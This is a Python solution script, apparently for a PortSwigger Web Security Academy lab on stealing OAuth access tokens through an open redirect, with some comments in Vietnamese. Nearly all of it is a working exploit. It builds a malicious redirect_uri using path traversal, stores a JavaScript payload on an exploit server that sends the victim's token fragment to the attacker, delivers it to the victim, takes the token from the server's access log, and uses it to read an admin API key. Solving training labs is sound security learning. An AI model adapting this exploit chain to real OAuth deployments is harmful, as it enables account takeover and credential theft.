# python oauth2_solution_4.py -t https://0a960046036281a7807f177800c70044.web-security-academy.net/ -u wiener -p peter -es https://exploit-0a4f005703bf81d980c316d9018600f6.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse
import sys
import time
from urllib.parse import urlparse, parse_qs


class OAuth2Exploit:
    def __init__(self, target_url, username, password, exploit_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.exploit_server = exploit_server.rstrip('/')

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            
    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\").*(?=\")", html_text)
        if match:
            return match[0]
        return None
    
    def login(self, follow_redirects=False):
        url = f"{self.url}/login"
        
        respone_get_login = self.send_request_get(url=url)
        
        csrf = self.extract_csrf_token(html_text=respone_get_login.text)
        if (not csrf):
            print(f"[!] Failed extract csrf token!")
            sys.exit(1)
            
        print(f"[!] DEBUG csrf token: {csrf}")
        
        data = {
            "username": f"{self.username}",
            "password": f"{self.password}",
            "csrf": csrf
        }
        
        respone_login = self.session.post(url=url, data=data, follow_redirects=follow_redirects)
        return respone_login
    
    def logout(self, follow_redirects=False):
        url = f"{self.url}/logout"
        
        respone_logout = self.session.get(url=url, follow_redirects=follow_redirects)
        return respone_logout

    def my_account(self, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"
        response = self.session.get(url=my_account_url, follow_redirects=follow_redirects)
        return response

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def send_request_post(self, url, data=None, headers=None, follow_redirects=False):
        response = self.session.post(url=url, data=data, headers=headers, follow_redirects=follow_redirects)
        return response

    def action_payload_exploit_server(self, formAction, payload=None, follow_redirects=False):
        url = self.exploit_server

        data = {
            "urlIsHttps": "on",
            "responseFile": "/exploit",
            "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8",
            "responseBody": payload,
            "formAction": formAction,
        }

        respone = self.session.post(url=url, data=data, follow_redirects=follow_redirects)
        return respone


def main():
    parser = argparse.ArgumentParser(description="Lab: Stealing OAuth access tokens via an open redirect")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Attacker server URL (e.g. http://exploit-xxx.exploit-server.net/exploit)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = OAuth2Exploit(args.target, args.username, args.password, args.exploit_server, args.proxy)

    # Step 1:
    print("\n[*] Step 1: Login và lấy URL OAuth2 init để thực hiện chức năng liên kết account với social media")
    response_my_account = exploit_bot.my_account(follow_redirects=True)
    
    url_step_1 = re.findall(r"(?<=\<meta\shttp\-equiv\=refresh\scontent\=\'3\;url\=).*(?=\')", response_my_account.text)
    if (not url_step_1[0]):
        print(f"[!] Failed to get URL OAuth2 init!")
        sys.exit(1)
    print(f"[!] DEBUG URL step 1: {url_step_1[0]}")
    
    oauth_domain = re.findall(r"(?<=https:\/\/).*?(?=\/)", urllib.parse.unquote_plus(url_step_1[0]))
    oauth_url = f"https://{oauth_domain[0]}"
    print(f"[+] OAuth domain: {oauth_domain[0]}")
    print(f"[+] OAuth URL: {oauth_url}")
    parsed_url = urlparse(url_step_1[0])
    query_params = parse_qs(parsed_url.query)

    # Lấy giá trị của từng tham số (parse_qs trả về list, nên lấy phần tử đầu tiên)
    client_id = query_params.get('client_id', [None])[0]
    redirect_uri = query_params.get('redirect_uri', [None])[0]
    response_type = query_params.get('response_type', [None])[0]
    scope = query_params.get('scope', [None])[0]
    nonce = query_params.get('nonce', [None])[0]

    # In ra để kiểm tra
    print(f"client_id: {client_id}")
    print(f"redirect_uri: {redirect_uri}")
    print(f"response_type: {response_type}")
    print(f"scope: {scope}")
    print(f"nonce: {nonce}")
    
    # Step 2:
    print("\n[*] Step 2: Theo dõi URL authorization để lấy form đăng nhập")
    response_step_2 = exploit_bot.send_request_get(url=url_step_1[0], follow_redirects=True)
    
    endpoint_step_2_login = re.findall(r"(?<=action=\").*?(?=\")", response_step_2.text)
    url_step_2_login = oauth_url + endpoint_step_2_login[0]
    print(f"[+] Endpoint đăng nhập: {url_step_2_login}")

    data_step_2_login = {
        "username": "wiener",
        "password": "peter"
    }
    
    # Step 3:
    print("\n[*] Step 3: Gửi thông tin đăng nhập")
    response_step_2 = exploit_bot.send_request_post(url=url_step_2_login, data=data_step_2_login, follow_redirects=True)
    # print(f"[! DEBUG: {response_step_2.status_code}")
    # print(f"[! DEBUG: {response_step_2.text}")
    endpoint_step_3_confirm_permission = re.findall(r"(?<=action=\").*?(?=\")", response_step_2.text)
    url_step_3_confirm_permission = oauth_url + endpoint_step_3_confirm_permission[0]
    print(f"[+] Endpoint xác nhận quyền: {url_step_3_confirm_permission}")
    
    # Step 4:
    print("\n[*] Step 4: Xác nhận cấp quyền")
    response_step_3 = exploit_bot.send_request_post(url=url_step_3_confirm_permission, follow_redirects=False)
    location = response_step_3.headers.get("Location")
    print(f"[+] Location header: {location}")
    
    # Step 5: Store payload
    print("\n[*] Step 6: Store payload ")

    malicious_redirect_uri = f"{redirect_uri}/../../post/next?path={exploit_bot.exploit_server}/exploit"
    
    # Xây dựng URL OAuth2 đầy đủ với redirect_uri độc hại
    # Sử dụng các tham số đã lấy được
    oauth_auth_url = (
        f"{oauth_url}/auth?"
        f"client_id={client_id}"
        f"&redirect_uri={urllib.parse.quote(malicious_redirect_uri, safe='')}"
        f"&response_type={response_type}"
        f"&nonce={nonce}"
        f"&scope={urllib.parse.quote(scope, safe='')}"
    )

    payload = f'''
    <script>
        if (!document.location.hash) {{
            window.location = "{oauth_auth_url}";
        }} else {{
            window.location = '/?' + document.location.hash.substr(1);
        }}
    </script>
    '''
    print(f"[+] DEBUG: {payload}")
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="STORE", follow_redirects=True)
    
    # Step 6: Send payload to victim
    print("\n[*] Step 7: Send payload to victim")
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="DELIVER_TO_VICTIM", follow_redirects=True)
    
    # Step 7: Check log exploit server
    print("\n[*] Step 8: Check log exploit server")
    response_log = exploit_bot.action_payload_exploit_server(payload=payload, formAction="ACCESS_LOG", follow_redirects=True)
    print(f"[+] DEBUG: {response_log.text}")
    
    access_token = re.findall(r"(?<=access_token=)[^&\s]+", response_log.text)
    if (not access_token[-1]):
        print(f"[!] Failed to get access_token!")
        sys.exit(1)
    token = access_token[-1]
    print(f"[+] Access token: {token}")

    print("\n[*] Step 9: Gọi /me để lấy thông tin admin và API key")
    
    me_url = f"{oauth_url}/me"
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    
    response_me = exploit_bot.send_request_get(url=me_url, headers=headers, follow_redirects=False)
    print(f"[+] /me response: {response_me.text}")
    
    # Trích xuất API key
    apikey_match = re.search(r'"apikey":"([^"]+)"', response_me.text)
    if not apikey_match:
        print("[!] Failed to find apikey in /me response!")
        sys.exit(1)
    
    apikey = apikey_match.group(1)
    print(f"[+] API key: {apikey}")

    print("\n[*] Step 10: Submit API key")
    
    submit_url = f"{exploit_bot.url}/submitSolution"
    data = {"answer": apikey}
    
    response_submit = exploit_bot.session.post(
        url=submit_url,
        data=data,
        follow_redirects=True
    )
    
    print(f"[+] Submit response status: {response_submit.status_code}")
    if "Congratulations" in response_submit.text or response_submit.status_code == 200:
        print("[+] Lab solved!")
    else:
        print("[-] Failed to solve lab. Check the response.")

if __name__ == "__main__":
    main()